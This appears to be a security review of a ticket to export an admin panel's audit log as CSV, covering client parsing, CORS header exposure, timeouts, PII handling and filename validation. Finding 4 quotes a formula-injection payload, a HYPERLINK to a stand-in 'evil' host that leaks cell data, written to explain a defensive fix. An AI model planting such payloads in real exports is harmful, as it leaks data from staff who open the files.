## Security consult: PAN-045, export the audit log as CSV (read-only)

The biggest problems: the API client as written can't download a CSV at all, and the browser may hide the response headers this ticket depends on. On CSV/formula injection, the open question is whether org-admin-api escapes formula cells (Q1).

Files I read: `/home/user/admin-pan/work/tickets/PAN-045/ticket.md`, `/home/user/admin-pan/src/api/client.ts`, `/home/user/admin-pan/src/api/attachments.ts`, `/home/user/admin-pan/src/api/openapi.json` (lines 14644-14900 for `/api/v1/audit-logs/export`, lines 1051-1200 for `AuditLogRead`), `/home/user/admin-pan/src/features/audit-log/api/queries.ts`, `/home/user/admin-pan/src/features/audit-log/data/search.ts`, `/home/user/admin-pan/src/features/reports/lib/csv.ts`, `/home/user/admin-pan/nginx/security-headers.conf`.

### Findings

1. **High (functional and security): the client rejects a CSV reply.** In `src/api/client.ts:74-103`, every 200 response that isn't JSON becomes `ApiError('invalid_response')`. The only exception is the attachment image path (`attachments.ts:21-27`). So a `text/csv` 200 from `/api/v1/audit-logs/export` fails today. Also, the client sends `Accept: application/json` by default (`client.ts:128`), so the API could answer 406.
2. **High: the browser may hide the headers the ticket needs.** `X-Export-Truncated`, `X-Export-Row-Count` and `Content-Disposition` are not on the list of headers a cross-origin page can always read. Unless the API sends `Access-Control-Expose-Headers` with all three, `response.headers.get()` returns `null`. Earlier tickets only confirmed that `Retry-After` is exposed (PAN-009), and `ETag` was an open question in PAN-046. If the truncation header is hidden, the UI would wrongly treat a 10,000-row cut-off export as complete.
3. **Medium: the shared filter builder adds `limit`/`offset`.** `toAuditListParams` (`queries.ts:28-50`) always adds them through `toPageParams`. The export endpoint says `limit`/`offset` are not accepted, so reusing the builder as it is gives a 422 or undefined behaviour. The builder does drop bad UUIDs and app keys and holds no free text or email, which is good.
4. **Medium: formula injection.** `AuditLogRead` has attacker-controlled text: `user_agent` (any client can set it, including on failed sign-ins without an account), `actor_label`, `changes` (an arbitrary object) and possibly `ip` (if it is taken from a forwarded header). Example: someone attempts a sign-in with `User-Agent: =HYPERLINK("https://evil/?"&A1,"x")`, staff export, and the formula runs or leaks data when the file is opened in Excel or Sheets. The old client-side guard (`reports/lib/csv.ts:8`) went away with PAN-016. Nothing I can see in this repo shows whether ADM-022 escapes formula cells, because the OpenAPI text doesn't say.
5. **Medium: the 15 s timeout is too short and can't be extended per call.** `timedFetch` gives every GET 15 s (`client.ts:38-41`). A per-call signal is combined with that timeout through `AbortSignal.any`, so a caller can only shorten it. Producing 10,000 rows can take longer, and a timeout would look like a network error.
6. **Info: the file is sensitive personal data.** Each row can hold IP, user agent, `actor_label` (possibly an email) and `changes`. The file must not end up in any cache, storage or log on our side.
7. **Low: the object URL is released immediately.** `downloadCsv` in `reports/lib/csv.ts:154` revokes it with `setTimeout(..., 0)`. Some browsers (Safari, older Firefox) can abort the download if the URL is released that early.
8. **Already OK:** the CSP has no limit that blocks a blob download (`img-src blob:` is irrelevant here). `connect-src` already allows the API origin. A 401 already triggers `notifyUnauthorized` through the middleware.

### Recommendations

- **R2/R6, AC1: a narrow CSV exception in `src/api/`, following the attachments pattern.**
  - Add `src/api/audit-export.ts`.
  - The JSON check in `client.ts` should skip a response only when all three hold: status 200, path exactly `^/api/v1/audit-logs/export$`, and content type normalised to `text/csv`. Anything else keeps failing.
  - Call `api.GET('/api/v1/audit-logs/export', { params: { query }, parseAs: 'blob', headers: { Accept: 'text/csv, application/json' }, signal })`. Errors still come back as the JSON envelope.
  - Build the saved file as `new Blob([data], { type: 'text/csv;charset=utf-8' })` with a fixed type, never the type from the response.
  - Add a byte limit as a safeguard, e.g. 50 MB.
  - No `fetch` call in the feature, so `no-http-outside-api.test.ts` stays green.
  - The token stays in the header only. Never use `window.open`, `location.href` or `<a href>` pointing at the API URL (R5).
- **Timeout (finding 5):** set a longer timeout only for this path inside `timedFetch`, e.g. 60-120 s, and keep the defaults for everything else.
- **AC1: separate export params.** Add `toAuditExportParams(search)`, typed against `paths['/api/v1/audit-logs/export']['get']['parameters']['query']`, that shares the filter mapping and never adds paging. Unit-test that the result has no `limit` or `offset` key. A `satisfies` check alone won't catch extra keys that come in through a spread.
- **AC2: file name.** Read the name from `Content-Disposition`: plain `filename=` only, or decode `filename*=UTF-8''` strictly.
  - Accept it only if it matches an allowlist such as `^[A-Za-z0-9._-]{1,100}\.csv$`. Otherwise use the fixed name `audit-log-export.csv`.
  - Always force the `.csv` extension. Strip control characters, `/` and `\`.
  - Never build the name from filter values.
  - Test with `../x.csv`, `a.exe`, a quoted or encoded `filename*`, and a missing header.
- **AC3: truncation notice. Treat a missing header as "unknown", not as "complete".**
  - Truncated only when the header is exactly `true`.
  - Row count only if it matches `/^\d+$/` and is no more than 10,000.
  - If `X-Export-Truncated` is missing (the headers-not-exposed case), show a warning that the export couldn't be confirmed as complete. Don't stay silent.
  - The truncated message says "Exported N rows; narrow the date range". Announce it with `role="status"` (R10).
- **Formula injection, R6 plus defence in depth:**
  - The API generates the file, so the fix belongs there. Confirm that ADM-022 adds a leading `'` to cells starting with `= + - @ \t \r` (also check `changes` written out as JSON, `user_agent` and `actor_label`).
  - If it doesn't, raise an org-admin-api follow-up (R1/R7) and ask Ming whether PAN-045 waits for it.
  - Don't parse and rewrite the CSV in the UI. A second parser risks corrupting the data and copies an API rule.
  - Add a test that the saved bytes are exactly what the API sent, so nothing quietly changes them later.
- **PII handling, R3/R5:**
  - Use `useMutation`, not `useQuery`, so the CSV never sits in the query cache.
  - Drop the blob reference after saving. Never write it to storage.
  - Never log the CSV text, the headers or a full error response to the console, toasts or error reports.
  - Toasts and messages show only the row count and file name.
- **Mid-download sign-out (R3):** note `currentAuthEpoch()` when the export starts and check it before saving. If the session changed (sign-out or account switch), throw the data away. Abort the request when the user leaves the page.
- **Double click, AC5:** block re-entry with a ref set synchronously plus `isPending`. Disable the button and set `aria-busy` while it runs. Test that two quick clicks send one request.
- **R4, AC4:** gate the action on `admin:audit:read`, but still handle 403 from the API (show the error message and the `X-Request-ID`). Next to the button, say that each export is recorded in the audit log (`audit_log.exported`).
- **Object URL (finding 7):** revoke it after a delay of about 30-60 s, or on unmount. Add `rel="noopener"` and remove the `<a>` element after clicking.
- **R8 tests: mock at the network layer.**
  - Every mocked response must include `Access-Control-Expose-Headers`, or the tests pass for the wrong reason.
  - Cases:
    - Filters are sent and paging params are absent.
    - Bearer header present and no token in the URL.
    - CSV saved with a safe name, plus a fallback-name case.
    - Truncation notice shows the count.
    - Missing truncation header leads to the "unknown" warning.
    - A non-CSV 200 is refused.
    - 401 → session handling, 403 and 422 show the envelope message, network error and timeout.
    - Double click sends one request.

### Risks

- If org-admin-api doesn't expose the export headers through CORS, AC2 and AC3 can't be met for real. Mocked tests would still pass. This blocks the ticket until it's confirmed.
- If the API doesn't escape formula cells, any anonymous visitor can plant a payload (via `user_agent`) that runs when staff open the export. Rated Medium: it needs a staff member to open the file in a spreadsheet, and the impact is data leaking through `HYPERLINK`, or code running on old Excel through DDE.
- Exports hold IP and user-agent data. Once saved, the file is outside our control, so the only safeguards are the notice and the API's audit entry. Ming may want a short warning about handling the file.
- Widening the JSON-only check is a sensitive place in the client. A loose path or type match would weaken invalid-response detection for every endpoint. Keep it exact and test it.

### Open questions

1. Does ADM-022 escape CSV formula cells, and which fields and characters does it cover? (Check the org-admin-api code on `main`.)
2. Does the API's `Access-Control-Expose-Headers` for `admin` origins include `X-Export-Truncated`, `X-Export-Row-Count`, `Content-Disposition` and `X-Request-ID`? If not, an org-admin-api follow-up is needed before this ticket can be done.
3. What does the API send with a 200 from the export (`Cache-Control: no-store`?), and does it accept `Accept: text/csv`, or does it return 406 for `application/json`?
4. Does the CSV include a UTF-8 BOM? If not, Excel will garble non-ASCII text. That should be fixed in the API, not by changing the bytes in the UI.
5. What is the typical time to produce 10,000 rows? That sets the per-path timeout.
6. Should the UI also offer the API's suggested narrowing ("set `to` to the last row's `occurred_at`"), or keep the ticket's day-based date-range wording? The date filter works in whole days, so an exact `to` timestamp can't be set from the current filters.

---
## Orchestrator note (2026-12-06): answers from org-admin-api `main` (read-only check)
- Q2 CORS: `app/core/cors.py` ADMIN_POLICY exposes `Retry-After, ETag, X-Request-ID, Content-Disposition, X-Export-Truncated, X-Export-Row-Count` — the export headers are readable.
- Q1 formula injection: `app/modules/audit/csv_export.py` `escape_cell` prefixes `'` for cells starting (also after spaces) with `= + - @ \t \r \n` and the full-width variants; `changes` is JSON-encoded then escaped. No UI rewrite needed.
- Q3: the 200 sets `text/csv; charset=utf-8`, `Content-Disposition: attachment; filename="audit-log-<UTC stamp>.csv"`, `Cache-Control: no-store`, `X-Content-Type-Options: nosniff`.
- Q4 BOM: `render_csv` writes no UTF-8 BOM (possible Excel follow-up for org-admin-api, not this ticket).
